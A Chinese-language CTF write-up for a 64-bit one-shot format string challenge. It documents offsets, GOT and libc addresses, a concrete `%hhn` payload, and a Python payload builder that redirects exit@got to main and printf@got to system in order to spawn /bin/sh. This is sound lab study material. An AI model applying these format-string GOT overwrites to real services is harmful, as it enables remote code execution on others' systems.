# ez_fmt —— 64 位一次性格式化字符串

- 日期：2026-10-08
- 分类：pwn / fmt
- 来源/平台：`HOST:PORT`
- 标签：#pwn #格式化字符串 #GOT #64位 #libc2.27 #hhn
- 状态：🟢**已复现（5/5 稳定拿 flag）**

## 1. 一句话结论

程序把 `&read` 当礼物送出来 → 算出 libc → 把 **`exit@got` 改成 `main`** 让程序自己循环，
再改 **`printf@got` 改成 `system`**，最后发 `/bin/sh`。

**⚠️ 两个关键点**：
1. 只有一次 `printf` + 结尾 `exit(0)` → **必须打 `exit@got`，或者用它造循环**
2. **必须用 `%hhn`（1 字节）而不是 `%hn`（2 字节）** —— 见第 7 节，这是踩了最久的坑

## 2. 环境与保护

```
checksec:
  RELRO: No RELRO          ← GOT 完全可写
  PIE:   No PIE            ← GOT 地址写死
  NX:    enabled
  Canary: No canary        ← 源码里 __readfsqword 是假的：
                              main 结尾 exit(0) 永不返回，校验被编译器删了
架构: 64 位 (x86-64)
libc: libc-2.27.so (Ubuntu 18.04)
```

## 3. 源码

```c
int __fastcall __noreturn main(int argc, const char **argv, const char **envp)
{
  char buf[200];                              // [rsp+10h] [rbp-D0h]
  unsigned __int64 v4;                        // [rsp+D8h] [rbp-8h]   ← 假 canary
  v4 = __readfsqword(0x28u);
  setvbuf(stdout, 0LL, 2, 0LL);
  setvbuf(stdin,  0LL, 2, 0LL);
  printf("Gift for you: %p\n", &read);        // ★ libc 白送
  puts("Enter a fmt string: ");
  read(0, buf, 0x100uLL);                     // 256 字节
  printf(buf);                                // ★ 漏洞，仅此一次
  exit(0);                                    // ★ 结束
}
```

## 4. 关键数值（全部已实测）

| 项 | 值 | 来源 |
|---|---|---|
| **偏移** | **8** | `AAAA%8$p` → `0x7024382541414141`（本地+远程都验过） |
| `exit@got` | `0x600b50` | `readelf -r ./pwn` |
| `printf@got` | `0x600b40` | 同上 |
| `main` | `0x400657` | 序言 `push rbp; mov rbp,rsp; sub rsp,0xe0` |
| `read` in libc-2.27 | `0x110020` | 低12位 `0x020`，与远程 gift 完全吻合 ✅ |
| `system` in libc-2.27 | `0x4f420` | |

**远程 banner**（两行，`puts` 让第二行带换行）：
```
Gift for you: 0x734fc5350020
Enter a fmt string: 
```

## 5. 利用过程（实测）

```
第 1 轮：exit@got ← main(0x400657)
         exit@got 原值 = exit@plt+6 = 0x400556
         0x400556 → 0x400657 只有低 2 字节不同
         → 写 2 个字节：0x57 到 0x600b50，0x06 到 0x600b51
         fmt = b'%6c%11$hhn%81c%12$hhn'
         → 程序 exit(0) 跳回 main，重新打印 Gift ✅

第 2 轮：printf@got ← system
         此刻 printf@got 已是 libc 真地址（第 1 轮 main 开头调用过）
         printf 与 system 同属一个 libc，高 4 字节相同 → 只写低 4 字节
         → 4 次 %hhn

第 3 轮：发 "/bin/sh" → printf(buf) 变成 system("/bin/sh") → shell
```

**flag**：

```
flag{***}
```

## 6. ⚠️ 方案 A（one_gadget）实测失败

| one_gadget | 约束 | 实测 |
|---|---|---|
| `0x4f322` | `[rsp+0x40] == NULL` | ❌ 无 shell |
| `0x10a38c` | `[rsp+0x70] == NULL` | ❌ 无 shell |
| `0x4f2c5` | `rcx == NULL` | ❌ 无 shell |

（72 / 256 字节 payload 都试过）

**结论**：one_gadget 的约束不是算出来就一定满足的。**这题用方案 B（循环）**。

## 7. ★★ 最大的坑：输出量太大会被服务掐断连接

**现象**：`recvuntil` 抛 `EOFError`，连接被关。

**一开始的误判**：以为是 payload 长度问题 / 偏移问题 / 时序问题。全错。

**真正原因**：

`%hn` 一次写 **2 字节**，要把计数撑到目标值（最大 65535）→ printf 吐出**几万个空格**。

```
成功那次:  system = 0x7c4a01 780420  → 低16位 0x0420 = 1056  → 只吐 1056 个空格   ✅
失败那次:  system = 0x77a1be b2b420  → 低16位 0xb420 = 46112 → 吐 4.6 万个空格    ❌ 连接被掐
```

**所以它是"时好时坏"的** —— 完全取决于 ASLR 让低 16 位是大是小。

**解法：改用 `%hhn`（一次写 1 字节）**

| | 一次写 | 计数最大 | 输出量 |
|---|---|---|---|
| `%hn` | 2 字节 | 65535 | **几万字符** ← 会被掐 |
| **`%hhn`** | **1 字节** | **255** | **几百字符** ← 稳 |

改了之后 **5/5 稳定成功**。

```python
fmt, printed = b'', 0
for i, (a, v) in enumerate(pairs):        # pairs 按字节值升序
    pad = (v - printed) & 0xff            # 只补到 255 以内
    if pad:
        fmt += b'%' + str(pad).encode() + b'c'
    fmt += b'%' + str(OFFSET + addr_at // 8 + i).encode() + b'$hhn'
    printed = (printed + pad) & 0xff
```

## 8. 踩坑记录

| 坑 | 现象 | 原因 / 解决 |
|---|---|---|
| **输出量过大** | `recvuntil` 抛 `EOFError`，连接被关 | `%hn` 要吐几万空格 → 服务掐连接。**改用 `%hhn`**（最大 255） |
| **EOFError 的通用含义** | `recvuntil` 报 EOF | **不是字符串没匹配**（那是超时），是**程序已退出/连接被关** |
| 一次性程序 | 发完 payload 还在等下一个提示 | 必须先把 `exit@got` 改成 `main` 造出循环，才有"下一个提示" |
| 本地 libc 不对 | gift 低 12 位 = `0x740` | 直接 `./pwn` 用的是 Kali 系统 libc。远程低 12 位 = `0x020` = 2.27 的 read ✅ |
| 偏移不是 6 | 这题是 **8** | main 帧布局不同 |
| one_gadget 不灵 | 三个全试过都不行 | 约束问题，走方案 B |
| 连接太密集 | 连续快速连接会被拒/立刻关 | 批量测试时加 `sleep` |

## 9. 文件

- `exp.py` —— pwntools 版（`%hhn`，方案 B）
- `exp_socket.py` —— 纯 socket 版，**实测 5/5 稳定拿 flag**
- `verify_payload.py` —— payload 逻辑验证（不需要 Linux）
- `pwn` / `libc.so.6` —— 题目二进制 + libc

## 10. 相关笔记

- 思路方法：`03_技法\pwn\格式化字符串解题思路.md`
- GOT/PLT 原理：`03_技法\pwn\GOT与PLT表.md`
- 模拟器：`03_技法\pwn\printf模拟器.py`（32位）/ `printf模拟器64.py`（64位）
